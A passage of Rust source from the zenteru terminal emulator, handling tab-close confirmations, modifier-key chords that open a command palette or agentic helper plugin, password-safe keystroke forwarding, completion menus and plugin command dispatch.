        }
    }

    /// Where a tab sits, for its menu: (its index, the tabs in its window).
    pub fn tab_place(&self, tid: &str) -> Option<(usize, usize)> {
        self.find_tab(tid).map(|(wi, ti)| (ti, self.windows[wi].tabs.len()))
    }

    /// A tab's menu (right-click): `close` it, or close the tabs to its
    /// `right`, to its `left`, or all the `others`. Idle shells close at
    /// once; when something runs in any of the tabs, it is asked first (in
    /// the tab for `close`, in a bar under the tabs for several).
    pub fn tab_menu_action(&mut self, op: &str, tid: &str) {
        self.close_cancel();
        let Some((wi, ti)) = self.find_tab(tid) else { return };
        let wid = self.windows[wi].id.clone();
        let ids: Vec<String> = self.windows[wi]
            .tabs
            .iter()
            .enumerate()
            .filter(|(i, _)| match op {
                "right" => *i > ti,
                "left" => *i < ti,
                "others" => *i != ti,
                _ => false,
            })
            .map(|(_, t)| t.id.clone())
            .collect();
        if op == "close" {
            return self.close_tab_or_ask(tid);
        }
        if ids.iter().any(|id| self.tab_busy(id)) {
            return self.ask(crate::close_guard::Question::Tabs { window: wid, tabs: ids });
        }
        for id in ids {
            self.close_tab(&id);
        }
    }

    /// What the bar under the tabs of window `wid` asks, and the words for
    /// it. (A question about one tab is asked in that tab.)
    pub fn question(&self, wid: &str) -> Option<(crate::close_guard::Question, crate::close_guard::Words)> {
        use crate::close_guard::{Question, Words, plain, quit_detail, running_summary, tabs_question};
        let q = self.close_guard.asking()?;
        let words = match q {
            Question::Tab(_) => return None,
            Question::Quit => {
                let (tabs, jobs) = self.running_jobs(None);
                Words {
                    question: "quit zenteru?".into(),
                    detail: quit_detail(tabs, &jobs),
                    go: "quit",
                    go_tip: "quit zenteru and everything running in it · ⌘Q".into(),
                    keep: "keep open",
                    keep_tip: "keep zenteru open · esc or any other key",
                }
            }
            Question::Window(window) if window == wid => {
                let (tabs, jobs) = self.running_jobs(Some(wid));
                Words {
                    question: "close this window?".into(),
                    detail: quit_detail(tabs, &jobs),
                    go: "close",
                    go_tip: "close the window and everything running in it".into(),
                    keep: "keep",
                    keep_tip: "keep the window · esc or any other key",
                }
            }
            Question::Tabs { window, tabs } if window == wid => {
                let jobs: Vec<String> = tabs
                    .iter()
                    .filter_map(|id| self.find_tab(id))
                    .filter_map(|(wi, ti)| self.windows[wi].tabs[ti].session())
                    .filter_map(|sid| self.sessions.get(sid))
                    .filter(|s| s.busy())
                    .map(|s| s.job_label())
                    .collect();
                Words {
                    question: tabs_question(tabs.len()),
                    detail: running_summary(&jobs),
                    go: "close",
                    go_tip: "close these tabs and what runs in them".into(),
                    keep: "keep",
                    keep_tip: "keep the tabs · esc or any other key",
                }
            }
            Question::Script { window, name, plan } if window == wid => {
                let line = plain(plan.line.as_deref().unwrap_or_default());
                Words {
                    question: format!("run {}?", plain(name)),
                    go: "run",
                    go_tip: format!("run it in a new tab: {line}"),
                    detail: line,
                    keep: "don't run",
                    keep_tip: "don't run it · esc or any other key",
                }
            }
            _ => return None,
        };
        Some((q.clone(), words))
    }

    /// How see-through the windows are (settings: `window`): every window
    /// changes at once, and the choice is saved.
    pub fn set_glass(&mut self, glass: Glass) {
        self.glass = glass;
        let here = self.glass_here();
        for w in &mut self.windows {
            w.handle.set_glass(glass);
            w.shade.set(here, zenteru_text::palette::current().light, Instant::now());
            w.dirty = true;
        }
        self.save_setting("window", glass.as_str());
    }

    /// A press in window `wid` at (x, y) pixels while something is asked: a
    /// button of the question takes a left click, the rest of the question
    /// and anywhere else keep things as they are. True when the press was
    /// on the question, and goes no further.
    pub fn confirm_click(&mut self, wid: &str, x: f32, y: f32, left: bool, clicks: isize) -> bool {
        if self.close_guard.asking().is_none() {
            return false;
        }
        // The second half of a double click on a tab's × isn't an answer
        // to what the first half asked.
        if clicks > 1 {
            return true;
        }
        let hit = self.win(wid).and_then(|w| w.hits.confirm.iter().find(|(_, r)| inside(*r, x, y)).map(|(c, _)| c.clone()));
        let on_it = hit.is_some();
        self.confirm(hit.filter(|_| left).unwrap_or(Confirm::Keep));
        on_it
    }

    /// How many tabs a window has, or all of them together, and the jobs
    /// running in them, in window and tab order.
    pub fn running_jobs(&self, window: Option<&str>) -> (usize, Vec<String>) {
        let mut tabs = 0;
        let mut jobs = Vec::new();
        for w in self.windows.iter().filter(|w| window.is_none_or(|id| w.id == id)) {
            for t in &w.tabs {
                tabs += 1;
                if let Some(s) = t.session().and_then(|sid| self.sessions.get(sid)).filter(|s| s.busy()) {
                    jobs.push(s.job_label());
                }
            }
        }
        (tabs, jobs)
    }

    /// The password banner's buttons (and Esc / a second Enter): clear the
    /// line, or send it once.
    pub fn secret_choice(&mut self, sid: &str, send: bool) {
        let Some(s) = self.sessions.get_mut(sid) else { return };
        s.secret_in_line = false;
        s.confirm_enter = false;
        s.s.dirty.store(true, Ordering::Release);
        if send {
            self.send_user(sid, b"\r");
        } else {
            self.send_user(sid, &[0x15]);
        }
        self.mark_session_dirty(sid);
    }

    /// Any other key: keep things as they are, if a question is up. True
    /// when one was (the key is then spent on it).
    pub fn close_cancel(&mut self) -> bool {
        let cancelled = self.close_guard.take().is_some();
        if cancelled {
            self.windows.iter_mut().for_each(|w| w.dirty = true);
        }
        cancelled
    }

    /// Focus left the window.
    pub fn chord_reset(&mut self) {
        self.cmd_chord.reset();
        self.opt_chord.reset();
        self.alt_chord.reset();
    }

    /// A modifier key changed in window `wid` (raw modifierFlags).
    pub fn modifier_flags(&mut self, wid: &str, flags: u64) {
        let cmd = self.cmd_chord.flags(flags) | self.alt_chord.flags(flags);
        let opt = self.opt_chord.flags(flags);
        // Caps lock: a password field says so.
        if let Some(wi) = self.win_index(wid) {
            self.windows[wi].dirty |= self.password_shown(wi);
        }
        if cmd && self.cmd_chord_on {
            self.cmd_chord_fire(wid);
        }
        if opt {
            self.opt_chord_fire(wid);
        }
    }

    /// Left ⌥ + right ⌥, per the setting: the agentic helper (with a side
    /// panel focused: back to the terminal; with no helper: the command
    /// palette), the command palette, or nothing.
    fn opt_chord_fire(&mut self, wid: &str) {
        use crate::settings::OptChord;
        let Some((palette_open, panel)) = self.win(wid).map(|w| (w.palette.is_some(), w.focus == Focus::Panel)) else { return };
        match self.opt_chord_to {
            OptChord::Nothing => {}
            OptChord::Agent if !palette_open && (panel || self.pick_agent().is_some()) => self.open_agent(wid),
            OptChord::Agent | OptChord::Commands => self.cmd_chord_fire(wid),
        }
    }

    fn cmd_chord_fire(&mut self, wid: &str) {
        self.toggle_commands(wid);
    }

    /// `command-chord on | off`: ⌘ + ⌘ and ⌥ + ⌘. Err: what to type
    /// instead (shown in the palette).
    pub fn set_cmd_chord(&mut self, wid: &str, arg: &str) -> Result<(), String> {
        let Some(on) = crate::settings::on_off(arg) else {
            return Err(cmd_chord_usage(arg));
        };
        self.cmd_chord_on = on;
        self.save_setting("command_chord", on);
        self.say(wid, if on { "⌘ + ⌘ and ⌥ + ⌘ now open commands" } else { "⌘ + ⌘ and ⌥ + ⌘ now do nothing" });
        Ok(())
    }

    /// What went wrong: a notice in window `wid`, on its active tab.
    pub fn notice(&mut self, wid: &str, text: &str, action: Option<crate::notices::NoticeAction>) {
        let tab = self.win(wid).and_then(|w| w.active_tab_id());
        self.notices.push(wid, tab.as_deref(), text, action);
        if let Some(w) = self.win(wid) {
            w.dirty = true;
        }
    }

    /// What went as asked: a word in the status bar of window `wid`.
    pub fn say(&mut self, wid: &str, text: &str) {
        if let Some(w) = self.win(wid) {
            w.dirty = true;
            self.notices.say(wid, text, Instant::now());
        }
    }

    /// A notice's button: its action, or × (dismiss).
    pub fn notice_click(&mut self, wid: &str, id: u64, action: bool) {
        let Some(n) = self.notices.dismiss(id) else { return };
        if let Some(w) = self.win(wid) {
            w.dirty = true;
        }
        if !action {
            return;
        }
        match n.action {
            Some(crate::notices::NoticeAction::RetryMusic(line)) => self.music(wid, "music", &line),
            Some(crate::notices::NoticeAction::OpenSettings) => self.open_settings(wid),
            Some(crate::notices::NoticeAction::Open(what)) => self.open_externally(wid, what.clone(), what, false),
            None => {}
        }
    }

    /// A helper's name for `set-helper` and the settings: the plugin's name
    /// (its `hello`), else its handler.
    pub fn agent_name(&self, reg: &zenteru_term::api::Registration) -> String {
        let n = self.api.as_ref().map(|a| a.conn_name(reg.conn)).unwrap_or_default();
        if n.is_empty() { reg.handler.clone() } else { n }
    }

    /// The registered helper called `name` (plugin name, handler or title).
    fn find_agent(&self, name: &str) -> Option<zenteru_term::api::Registration> {
        let name = name.to_lowercase();
        let regs = self.api.as_ref()?.registrations("agent");
        regs.into_iter().find(|r| {
            self.agent_name(r).to_lowercase() == name
                || r.handler.to_lowercase() == name
                || r.params.get("title").as_str().is_some_and(|t| t.to_lowercase() == name)
        })
    }

    /// The registered helper with the highest `priority`: the one that
    /// gets a palette line matching no command.
    pub fn top_agent(&self) -> Option<zenteru_term::api::Registration> {
        let regs = self.api.as_ref()?.registrations("agent");
        regs.into_iter().max_by_key(|r| r.params.get("priority").as_i64().unwrap_or(0))
    }

    /// Which helper ⌥ + ⌥ opens: the default if it's running, else the one
    /// used last, else the one with the highest priority, else none.
    pub fn pick_agent(&self) -> Option<zenteru_term::api::Registration> {
        [self.default_agent.as_deref(), self.recent_agent.as_deref()]
            .into_iter()
            .flatten()
            .find_map(|n| self.find_agent(n))
            .or_else(|| self.top_agent())
    }

    pub fn note_agent_used(&mut self, reg: &zenteru_term::api::Registration) {
        let name = self.agent_name(reg);
        if self.recent_agent.as_deref() != Some(name.as_str()) {
            let _ = crate::settings::set("recent_agent", name.as_str());
            self.recent_agent = Some(name);
        }
    }

    /// Left ⌥ + right ⌥: open the agentic helper (`source: "open"`, empty
    /// `text`; see docs/AGENTIC_HELPERS.md). With a side panel focused, it
    /// goes back to the terminal instead. No helper: nothing happens.
    pub fn open_agent(&mut self, wid: &str) {
        let password = {
            let sid = self.win(wid).and_then(|w| w.active_session()).map(String::from);
            sid.iter().for_each(|sid| self.sync_password_mode(sid));
            sid.and_then(|sid| self.sessions.get(&sid)).is_some_and(|s| s.pwd.active)
        };
        let Some(w) = self.win(wid) else { return };
        if w.focus == Focus::Panel {
            w.focus = Focus::Terminal;
            w.dirty = true;
            return;
        }
        if password || w.palette.is_some() {
            return;
        }
        let Some(reg) = self.pick_agent() else { return };
        let w = self.win(wid);
        let tid = w.as_ref().and_then(|w| w.tabs.get(w.active)).map(|t| t.id.clone());
        let sid = w.and_then(|w| w.active_session()).map(String::from);
        let args = Json::obj().with("text", "").with("window_id", wid).with("tab_id", tid).with("session_id", sid).with("source", "open");
        self.note_agent_used(&reg);
        self.call_handler(&reg, args);
    }

    /// `option-to-agent on | off | set-helper [NAME]`: `on`, left ⌥ +
    /// right ⌥ opens the agentic helper; `off`, the command palette (the
    /// settings page also offers nothing). `set-helper` alone clears the
    /// default.
    pub fn set_opt_chord(&mut self, wid: &str, arg: &str) -> Result<(), String> {
        use crate::settings::OptChord;
        let arg = arg.trim();
        let (verb, rest) = arg.split_once(char::is_whitespace).map_or((arg, ""), |(v, r)| (v, r.trim()));
        let on = match verb.to_lowercase().as_str() {
            "on" => true,
            "off" => false,
            "set-helper" => {
                let msg = if rest.is_empty() || rest.eq_ignore_ascii_case("none") {
                    self.default_agent = None;
                    self.save_setting("default_agent", Json::Null);
                    "default agentic helper cleared: recently used, then highest priority".to_string()
                } else {
                    let running = self.find_agent(rest).map(|r| self.agent_name(&r));
                    let name = running.clone().unwrap_or_else(|| rest.to_string());
                    self.save_setting("default_agent", name.as_str());
                    self.default_agent = Some(name.clone());
                    match running {
                        Some(_) => format!("default agentic helper: {name}"),
                        None => format!("default agentic helper: {name} (not running now)"),
                    }
                };
                self.say(wid, &msg);
                return Ok(());
            }
            _ => return Err(opt_chord_usage(arg)),
        };
        self.opt_chord_to = if on { OptChord::Agent } else { OptChord::Commands };
        self.save_setting("option_chord", self.opt_chord_to.as_str());
        self.say(wid, if on { "left ⌥ + right ⌥ now opens the agentic helper" } else { "left ⌥ + right ⌥ now opens commands" });
        Ok(())
    }

    /// `trim`: strip whitespace around the command line being typed. zsh
    /// with zenteru's integration trims its real buffer (shell/zenteru.zsh);
    /// elsewhere (bash, ssh) editing keys work from what's on screen.
    pub fn trim_line(&mut self, sid: &str) {
        let Some(s) = self.sessions.get(sid) else { return };
        let bytes = {
            let t = s.s.term.lock().unwrap();
            if t.alt_screen() {
                return;
            }
            let integrated = t.prompt.phase == PromptPhase::Editing && t.prompt.input_start.is_some();
            if integrated && s.s.shell == "zsh" && s.s.is_shell_foreground() {
                b"\x1b[9237~".to_vec()
            } else {
                let (line, cur) = t.edit_line();
                input::trim_keys(&line, cur)
            }
        };
        if !bytes.is_empty() {
            self.send_user(sid, &bytes);
        }
    }

    /// `info` / `version` / `zenteru`: print the splash above the prompt.
    pub fn show_splash(&mut self, wid: &str) {
        let Some(sid) = self.win(wid).and_then(|w| w.active_session()).map(String::from) else { return };
        let art = crate::splash::render(&self.splash_info(Some(&sid)));
        let Some(s) = self.sessions.get(&sid) else { return };
        let (alt, editing) = {
            let t = s.s.term.lock().unwrap();
            (t.alt_screen(), t.prompt.phase == PromptPhase::Editing && t.prompt.input_start.is_some())
        };
        if alt {
            return;
        }
        // (Only when the shell itself has the tty: the prompt mark is output,
        // and under ssh or any other program the key would be typed into it.)
        if editing && matches!(s.s.shell.as_str(), "zsh" | "bash") && s.s.is_shell_foreground() {
            // The shell prints it above the prompt and redraws the command
            // line, so nothing lands in history (shell/zenteru.zsh).
            let path = s.s.dir.join("info.ans");
            if std::fs::write(&path, art.as_bytes()).is_ok() {
                s.s.write(b"\x1b[9236~");
                return;
            }
        }
        self.with_term(&sid, |t| t.feed(art.as_bytes()));
    }

    /// Set the side-panel width (points) for every window, and save it.
    pub fn set_panel_width(&mut self, pt: f64) {
        self.panel_width_pt = pt.max(PANEL_MIN_PT).min(4000.0);
        let _ = crate::settings::set("panel_width", self.panel_width_pt);
        let ids: Vec<String> = self.windows.iter().map(|w| w.id.clone()).collect();
        for id in ids {
            self.relayout(&id);
        }
    }

    /// `music [sub…]`, `play`, `volume 40`, …: run off the main thread
    /// (AppleScript and permission prompts can take a moment).
    pub fn music(&mut self, wid: &str, name: &str, rest: &str) {
        let line = match name {
            "music" => rest.to_string(),
            "music_focus" => "focus".to_string(),
            other => format!("{other} {rest}"),
        };
        let tx = self.jobs_tx.clone();
        let tab = self.win(wid).and_then(|w| w.active_tab_id());
        let wid = wid.to_string();
        std::thread::spawn(move || {
            let result = crate::music::run(&line);
            let retry = result.as_ref().err().filter(|e| !crate::music::is_usage(e)).map(|_| crate::notices::NoticeAction::RetryMusic(line.trim().to_string()));
            let _ = tx.send(JobDone { window: wid, tab, result, retry });
            crate::view::wake_service();
        });
    }

    /// Quit once the last window is gone (after at least one existed).
    pub fn quit_when_empty(&self) -> bool {
        self.next_id > 1
    }

    /// Text from the IME / keyboard (insertText:).
    pub fn insert_text(&mut self, wid: &str, text: &str) {
        let Some(wi) = self.win_index(wid) else { return };
        self.windows[wi].dirty = true;
        if self.windows[wi].palette.is_some() {
            self.commands_text(wid, text);
            return;
        }
        if self.windows[wi].on_settings() && self.windows[wi].focus == Focus::Terminal {
            self.settings_text(wid, text);
            return;
        }
        if self.windows[wi].focus == Focus::Panel {
            if let Some(p) = self.windows[wi].panel.clone().and_then(|id| self.panels.get_mut(&id)) {
                p.insert(text);
                p.preedit.clear();
                if let Some(d) = p.pads.get(p.pad) {
                    d.follow.set(true);
                }
            }
            return;
        }
        let Some(sid) = self.windows[wi].active_session().map(String::from) else { return };
        self.sync_password_mode(&sid);
        if let Some(s) = self.sessions.get_mut(&sid) {
            s.preedit.clear();
            s.menu = None;
        }
        self.send_user(&sid, text.as_bytes());
    }

    pub fn set_preedit(&mut self, wid: &str, text: &str) {
        let Some(wi) = self.win_index(wid) else { return };
        self.windows[wi].dirty = true;
        if let Some(p) = &mut self.windows[wi].palette {
            p.preedit = text.to_string();
            return;
        }
        if self.windows[wi].focus == Focus::Panel {
            if let Some(p) = self.windows[wi].panel.clone().and_then(|id| self.panels.get_mut(&id)) {
                p.preedit = text.to_string();
            }
            return;
        }
        if let Some(sid) = self.windows[wi].active_session().map(String::from) {
            if let Some(s) = self.sessions.get_mut(&sid) {
                s.preedit = text.to_string();
            }
        }
    }

    /// Bytes typed by the user: scroll to bottom, clear selection, queue
    /// behind a pending completion.
    pub fn send_user(&mut self, sid: &str, bytes: &[u8]) {
        self.stirred = true;
        // The line the tab was opened for comes before anything typed there.
        self.enter_first_line(sid);
        self.sync_password_mode(sid);
        let Some(s) = self.sessions.get_mut(sid) else { return };
        if s.comp_pending.is_some() {
            s.queued.push((bytes.to_vec(), self.pressed));
            return;
        }
        s.selection = None;
        let cursor = s.s.term.lock().unwrap().cursor_abs();
        if bytes.iter().any(|&b| b >= 0x20 && b != 0x7f) {
            s.typed_line = Some(cursor.0);
        }
        if s.pwd.active {
            if let Some(mut secret) = s.pwd.sent(bytes, cursor) {
                self.secrets.remember(&secret);
                crate::password::overwrite(&mut secret);
                s.raw_pw = false;
            }
            if let Some(w) = self.windows.iter_mut().find(|w| w.id == s.window_id) {
                w.dirty = true;
            }
        }
        // What's on the line, roughly: printable input counts up, ⌫ down,
        // Enter / ⌃C / ⌃U reset.
        let mut len = s.line_len;
        let mut i = 0;
        while i < bytes.len() {
            match bytes[i] {
                b'\r' | b'\n' | 0x03 | 0x15 => len = 0,
                0x7f | 0x08 => len = len.saturating_sub(1),
                0x1b => {
                    // Skip an escape sequence (arrows etc. don't change the length).
                    i += 1;
                    if i < bytes.len() && (bytes[i] == b'[' || bytes[i] == b'O') {
                        i += 1;
                        while i < bytes.len() && !(0x40..=0x7e).contains(&bytes[i]) {
                            i += 1;
                        }
                    }
                }
                b if b >= 0x20 && (b & 0xC0) != 0x80 => len += 1,
                _ => {}
            }
            i += 1;
        }
        s.line_len = len;
        s.line_typed = len > 0;
        s.sending(bytes);
        s.s.term.lock().unwrap().scroll_to_bottom();
        if let Some(api) = &self.api {
            // `pwd.active` is what the tty says now, not as of the last
            // tick (`sync_password_mode` above): echo may have been turned
            // off since (sudo has just printed its prompt), and the first
            // keys of a password never reach a keystroke monitor.
            if !s.pwd.active && api.has_subscribers("keystroke") {
                api.emit("keystroke", Some(sid), crate::keystroke::event(sid, bytes, self.pressed));
            }
        }
        s.s.write(bytes);
    }

    fn with_term(&mut self, sid: &str, f: impl FnOnce(&mut zenteru_term::term::Terminal)) {
        if let Some(s) = self.sessions.get(sid) {
            f(&mut s.s.term.lock().unwrap());
            s.s.dirty.store(true, Ordering::Release);
        }
    }

    // ---- completion ---------------------------------------------------

    fn completion_provider(&self) -> Option<zenteru_term::api::Registration> {
        let api = self.api.as_ref()?;
        let regs = api.registrations("completion_provider");
        if regs.is_empty() {
            return None;
        }
        let src = platform::input_source_id();
        let prio = |r: &zenteru_term::api::Registration| r.params.get("priority").as_i64().unwrap_or(0);
        let matching = |r: &zenteru_term::api::Registration| {
            r.params.get("input_sources").as_arr().iter().filter_map(Json::as_str).any(|p| p != "*" && src.starts_with(p))
        };
        let wildcard = |r: &zenteru_term::api::Registration| r.params.get("input_sources").as_arr().iter().filter_map(Json::as_str).any(|p| p == "*");
        regs.iter().filter(|r| matching(r)).max_by_key(|r| prio(r)).or_else(|| regs.iter().filter(|r| wildcard(r)).max_by_key(|r| prio(r))).cloned()
    }

    fn ime_provider_for_current(&self) -> Option<zenteru_term::api::Registration> {
        let api = self.api.as_ref()?;
        let src = platform::input_source_id();
        api.registrations("completion_provider")
            .into_iter()
            .find(|r| r.params.get("input_sources").as_arr().iter().filter_map(Json::as_str).any(|p| p != "*" && src.starts_with(p)))
    }

    fn start_completion(&mut self, sid: &str, shift: bool, with_preedit: bool) {
        let Some(reg) = (if with_preedit { self.ime_provider_for_current() } else { self.completion_provider() }) else { return };
        let Some(s) = self.sessions.get(sid) else { return };
        let (line, cursor, cwd) = {
            let t = s.s.term.lock().unwrap();
            let (l, c) = t.edit_line();
            (l, c, t.prompt.cwd.clone())
        };
        // (A line with a control character in it is not offered: picked
        // from the menu, its line break would run it half way.)
        let plain: Vec<&String> = s.s.history.iter().filter(|h| !h.chars().any(char::is_control)).collect();
        let history: Vec<Json> = plain[plain.len().saturating_sub(50)..].iter().map(|h| Json::from(h.as_str())).collect();
        let args = Json::obj()
            .with("session_id", sid)
            .with("shift", shift)
            .with("line", line)
            .with("cursor", cursor)
            .with("preedit", s.preedit.clone())
            .with("input_source_id", platform::input_source_id())
            .with("cwd", cwd.or_else(|| s.s.cwd()))
            .with("shell", s.s.shell.clone())
            .with("history", Json::Arr(history));
        let timeout = reg.params.get("timeout_ms").as_i64().unwrap_or(400).clamp(50, 400) as u64;
        let Some(api) = &self.api else { return };
        let id = api.call(reg.conn, &reg.handler, args);
        self.calls.insert(id.clone(), CallWait { kind: PendingCall::Completion { session: sid.to_string() }, deadline: Instant::now() + Duration::from_millis(timeout) });
        if let Some(s) = self.sessions.get_mut(sid) {
            s.comp_pending = Some((id, Instant::now()));
        }
    }

    fn finish_completion(&mut self, sid: &str, result: Json) {
        let Some(s) = self.sessions.get_mut(sid) else { return };
        s.comp_pending = None;
        let had_preedit = !s.preedit.is_empty();
        let action = result.get("action").as_str().unwrap_or("passthrough").to_string();
        match action.as_str() {
            "insert" => {
                let item = MenuItem {
                    text: result.get("text").as_str().unwrap_or("").to_string(),
                    delete_before: result.get("delete_before").as_i64().unwrap_or(0).max(0) as usize,
                    display: String::new(),
                    annotation: String::new(),
                    source: String::new(),
                };
                if completion_keys(&item.text, item.delete_before).is_some() {
                    self.apply_item(sid, &item);
                } else {
                    self.passthrough_tab(sid, had_preedit);
                }
            }
            "menu" => {
                let items: Vec<MenuItem> = result
                    .get("items")
                    .as_arr()
                    .iter()
                    .map(|i| MenuItem {
                        text: i.get("text").as_str().unwrap_or("").to_string(),
                        delete_before: i.get("delete_before").as_i64().unwrap_or(0).max(0) as usize,
                        display: i.get("display").as_str().or(i.get("text").as_str()).unwrap_or("").replace(char::is_control, " "),
                        annotation: i.get("annotation").as_str().unwrap_or("").replace(char::is_control, " "),
                        source: i.get("source").as_str().unwrap_or("").to_string(),
                    })
                    .filter(|i| !i.text.is_empty() && completion_keys(&i.text, i.delete_before).is_some())
                    .take(200)
                    .collect();
                if items.is_empty() {
                    self.passthrough_tab(sid, had_preedit);
                } else {
                    let sel = result.get("selected").as_i64().unwrap_or(0).max(0) as usize;
                    let s = self.sessions.get_mut(sid).unwrap();
                    s.menu = Some(CompletionMenu { selected: sel.min(items.len() - 1), items });
                }
            }
            _ => self.passthrough_tab(sid, had_preedit),
        }
        let queued = self.sessions.get_mut(sid).map(|s| std::mem::take(&mut s.queued)).unwrap_or_default();
        let pressed = self.pressed;
        for (bytes, press) in queued {
            self.pressed = press;
            self.send_user(sid, &bytes);
        }
        self.pressed = pressed;
        self.mark_session_dirty(sid);
    }

    fn passthrough_tab(&mut self, sid: &str, had_preedit: bool) {
        if had_preedit {
            // The IME keeps Tab: re-deliver it through interpretKeyEvents.
            if let Some(s) = self.sessions.get(sid) {
                let wid = s.window_id.clone();
                if let Some(w) = self.windows.iter().find(|w| w.id == wid) {
                    w.handle.redeliver_tab();
                }
            }
            return;
        }
        if let Some(s) = self.sessions.get_mut(sid) {
            s.comp_pending = None;
            s.s.write(b"\t");
        }
    }

    fn apply_item(&mut self, sid: &str, item: &MenuItem) {
        let Some(s) = self.sessions.get_mut(sid) else { return };
        if !s.preedit.is_empty() {
            s.preedit.clear();
            let wid = s.window_id.clone();
            if let Some(w) = self.windows.iter().find(|w| w.id == wid) {
                w.handle.discard_marked_text();
            }
        }
        let s = self.sessions.get_mut(sid).unwrap();
        s.menu = None;
        if let Some(bytes) = completion_keys(&item.text, item.delete_before) {
            s.s.write(&bytes);
        }
    }

    fn menu_key(&mut self, sid: &str, key: &Key, mods: Mods) -> bool {
        let Some(s) = self.sessions.get_mut(sid) else { return false };
        let Some(m) = &mut s.menu else { return false };
        let n = m.items.len();
        match key {
            Key::Tab if mods.shift => m.selected = (m.selected + n - 1) % n,
            Key::Tab | Key::Down => m.selected = (m.selected + 1) % n,
            Key::Up => m.selected = (m.selected + n - 1) % n,
            Key::Enter | Key::Right => {
                let item = m.items[m.selected].clone();
                self.apply_item(sid, &item);
            }
            Key::Escape => s.menu = None,
            _ => {
                s.menu = None;
                return false;
            }
        }
        self.mark_session_dirty(sid);
        true
    }

    fn mark_session_dirty(&mut self, sid: &str) {
        if let Some(s) = self.sessions.get(sid) {
            s.s.dirty.store(true, Ordering::Release);
            let wid = s.window_id.clone();
            if let Some(w) = self.win(&wid) {
                w.dirty = true;
            }
        }
    }

    // ---- registrations / commands -------------------------------------

    fn keybinding_handler(&self, key: &Key, mods: Mods) -> Option<String> {
        let api = self.api.as_ref()?;
        if !(mods.cmd || mods.ctrl) {
            return None;
        }
        let ch = match key {
            Key::Text(t) => t.to_lowercase(),
            _ => return None,
        };
        api.registrations("command").into_iter().find_map(|r| {
            let kb = r.params.get("keybinding").as_str()?.to_lowercase();
            let parts: Vec<&str> = kb.split('+').collect();
            let k = *parts.last()?;
            let want = |m: &str| parts.contains(&m);
            (k == ch
                && want("cmd") == mods.cmd
                && want("shift") == mods.shift
                && (want("ctrl") || want("control")) == mods.ctrl
                && (want("alt") || want("opt") || want("option")) == mods.alt)
                .then(|| r.handler.clone())
        })
    }

    /// Call a plugin command with these arguments (plus the usual window,
    /// tab and session).
    pub fn invoke_command_args(&mut self, wid: &str, handler: &str, mut args: Json) {
        let Some(api) = &self.api else { return };
        let Some(reg) = api.registration(handler) else { return };
        let w = self.windows.iter().find(|w| w.id == wid);
        args.set("window_id", wid);
        args.set("tab_id", w.and_then(|w| w.active_tab_id()));
        args.set("session_id", w.and_then(|w| w.active_session()).map(String::from));
        let id = api.call(reg.conn, &reg.handler, args);
        self.calls.insert(id, CallWait { kind: PendingCall::Command, deadline: Instant::now() + Duration::from_secs(5) });
    }

    pub fn invoke_command(&mut self, wid: &str, handler: &str) {
        self.invoke_command_with(wid, handler, None);
    }

    /// Call a registered handler (fire and forget).
    pub fn call_handler(&mut self, reg: &zenteru_term::api::Registration, args: Json) {
        let Some(api) = &self.api else { return };
        let id = api.call(reg.conn, &reg.handler, args);
        self.calls.insert(id, CallWait { kind: PendingCall::Command, deadline: Instant::now() + Duration::from_secs(5) });
    }

    /// Run a palette command; `line` is the text after the command name
    /// when it was typed in the palette (`name args…`).
    pub fn invoke_command_with(&mut self, wid: &str, handler: &str, line: Option<&str>) {
        if let Some(b) = handler.strip_prefix("zenteru.") {
            self.builtin(wid, b);
            return;
        }
        let Some(api) = &self.api else { return };
        let Some(reg) = api.registration(handler) else { return };
        let w = self.windows.iter().find(|w| w.id == wid);
        let tid = w.and_then(|w| w.tabs.get(w.active)).map(|t| t.id.clone());
        let sid = w.and_then(|w| w.active_session()).map(String::from);
        let mut args = Json::obj().with("window_id", wid).with("tab_id", tid).with("session_id", sid);
        if let Some(line) = line {
            let argv: Vec<Json> = line.split_whitespace().map(Json::from).collect();
            args.set("line", line);
            args.set("argv", Json::Arr(argv));
            args.set("source", "commands");
        }
        let id = api.call(reg.conn, handler, args);
        self.calls.insert(id, CallWait { kind: PendingCall::Command, deadline: Instant::now() + Duration::from_secs(5) });
    }

    pub fn builtin(&mut self, wid: &str, name: &str) {
        match name {
            "new_tab" => {
                self.new_tab(wid, None, None, None);
            }
            "new_window" => {
                self.new_window(None, None, None);
            }
            "close_tab" => {
                if std::env::var_os("ZENTERU_DEBUG").is_some() {
                    eprintln!("zenteru: builtin close_tab (menu)");
                }
                if let Some(t) = self.win(wid).and_then(|w| w.tabs.get(w.active)).map(|t| t.id.clone()) {
                    self.close_tab(&t);
                }
            }
            "next_tab" | "prev_tab" => {
                if let Some(w) = self.win(wid) {
                    let n = w.tabs.len();
                    if n > 0 {
                        w.active = if name == "next_tab" { (w.active + 1) % n } else { (w.active + n - 1) % n };
                        w.dirty = true;
                    }
                }
            }
            "copy" | "cut" if self.win(wid).is_some_and(|w| w.focus == Focus::Panel) => {
                let pid = self.win(wid).and_then(|w| w.panel.clone());
                if let Some(p) = pid.and_then(|id| self.panels.get_mut(&id)) {
                    // Never copy a hidden (secret) input.
                    if let Some(t) = p.selected_text().filter(|_| !p.input_secret) {
                        platform::set_clipboard_text(&t);
                    }
                    if name == "cut" {
                        p.delete_selection();
                    }
                }
                if let Some(w) = self.win(wid) {
                    w.dirty = true;
                }
            }
            "copy" => self.copy(wid),
            "cut" => {}
            "paste" => self.paste(wid),
            "select_all" if self.win(wid).is_some_and(|w| w.focus == Focus::Panel) => {
                let pid = self.win(wid).and_then(|w| w.panel.clone());
                if let Some(p) = pid.and_then(|id| self.panels.get_mut(&id)) {
                    p.select_all();
                }
                if let Some(w) = self.win(wid) {
                    w.dirty = true;
                }
            }
            "select_all" => {
                if let Some(sid) = self.win(wid).and_then(|w| w.active_session()).map(String::from) {
                    if let Some(s) = self.sessions.get_mut(&sid) {
                        let t = s.s.term.lock().unwrap();
                        let start = Pos { line: t.dropped, col: 0 };
                        let end = Pos { line: t.abs_end() - 1, col: t.cols };
                        drop(t);
                        s.selection = Some(Selection { anchor: start, head: end });
                    }
                    self.mark_session_dirty(&sid);
                }
            }
            "command_chord" => self.notice(wid, &cmd_chord_usage(""), Some(crate::notices::NoticeAction::OpenSettings)),
            "option_to_agent" => self.notice(wid, &opt_chord_usage(""), Some(crate::notices::NoticeAction::OpenSettings)),
            "settings" => self.open_settings(wid),
            "trim" => {
                if let Some(sid) = self.win(wid).and_then(|w| w.active_session()).map(String::from) {
                    self.trim_line(&sid);
                }
            }
            "clear" => {
                if let Some(sid) = self.win(wid).and_then(|w| w.active_session()).map(String::from) {
                    self.with_term(&sid, |t| t.feed(b"\x1b[3J"));
